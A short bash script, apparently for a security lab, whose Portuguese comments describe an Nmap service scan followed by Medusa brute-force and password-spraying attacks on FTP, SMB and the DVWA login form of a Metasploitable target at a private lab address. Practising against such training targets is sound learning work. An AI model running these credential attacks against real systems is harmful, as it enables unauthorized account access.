ALVO_METASPLOITABLE="192.168.56.102"  
ALVO_DVWA="192.168.56.102"             
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

echo "=== 1. Descoberta de hosts e serviços (Nmap) ==="
nmap -sV -p 21,22,139,445,80 $ALVO_METASPLOITABLE

echo ""
echo "=== 2. Força bruta em FTP (Medusa) ==="
medusa -h $ALVO_METASPLOITABLE -U $USUARIOS -P $SENHAS -M ftp -t 4 -f

echo ""
echo "=== 3. Password spraying em SMB (Medusa) ==="
medusa -h $ALVO_METASPLOITABLE -U $USUARIOS -P $SENHAS -M smbnt -t 4 -f

echo ""
echo "=== 4. Força bruta em formulário web DVWA (Medusa) ==="

medusa -h $ALVO_DVWA -U $USUARIOS -P $SENHAS -M web-form \
  -m "FORM:/dvwa/login.php" \
  -m "DENY-SIGNAL:login.php" \
  -m "FORM-DATA:post?username=&password=&Login=Login" \
  -t 4 -f

echo ""
echo "=== Fim da execução ==="